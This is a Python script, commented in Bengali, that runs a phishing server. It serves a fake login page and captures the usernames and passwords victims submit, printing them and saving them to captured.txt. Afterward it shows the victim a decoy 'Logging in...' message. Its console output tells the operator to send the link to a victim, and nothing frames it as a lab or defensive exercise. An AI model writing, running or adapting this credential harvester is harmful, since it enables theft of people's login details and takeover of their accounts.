from http.server import BaseHTTPRequestHandler, HTTPServer
import socket
 
class Handler(BaseHTTPRequestHandler):
    def do_GET(self):
        if self.path == '/':
            # রুট পেজে HTML ফাইলটি লোড হবে
            try:
                with open("login.html", "rb") as file:
                    content = file.read()
                    self.send_response(200)
                    self.send_header("Content-type", "text/html")
                    self.end_headers()
                    self.wfile.write(content)
            except FileNotFoundError:
                self.send_response(404)
                self.end_headers()
                self.wfile.write(b"File not found")
        else:
            # যখন ভিকটিম লগইন করবে, তখন ডাটা এখানে আসবে
            # উদাহরণ: http://192.168.0.124:8080/?username=abc&password=123
            print(f"\n--- Captured Request ---")
            print(f"Path: {self.path}")
            
            # URL থেকে ডাটা প্যার্স করা
            if '?' in self.path:
                query = self.path.split('?')[1]
                params = {}
                for item in query.split('&'):
                    if '=' in item:
                        key, val = item.split('=', 1)
                        params[key] = val
                
                if 'username' in params and 'password' in params:
                    print(f"Username: {params['username']}")
                    print(f"Password: {params['password']}")
                    print("------------------------\n")
                    
                    # ডাটা একটি ফাইলে সেভ করা (opsional)
                    with open("captured.txt", "a") as f:
                        f.write(f"User: {params['username']}, Pass: {params['password']}\n")
            
            # ভিকটিমকে দেখানোর জন্য একটি সিম্পল মেসেজ
            self.send_response(200)
            self.send_header("Content-type", "text/html")
            self.end_headers()
            self.wfile.write(b"<h1>Logging in...</h1><p>Please wait, connecting to server...</p>")

def run():
    host = '0.0.0.0' # সব ইন্টারফেস লিসেন করবে
    port = 8080
    
    # আপনার আইপি প্রিন্ট করা
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.connect(("8.8.8.8", 80))
    ip = s.getsockname()[0]
    s.close()
    
    print(f"[*] Phishing Server Running on http://{ip}:{port}")
    print(f"[*] Send this link to victim: http://{ip}:{port}/")
    print("[*] Waiting for credentials...\n")

    server = HTTPServer((host, port), Handler)
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        print("\n[*] Server stopped.")
        server.server_close()

if __name__ == "__main__":
    run()
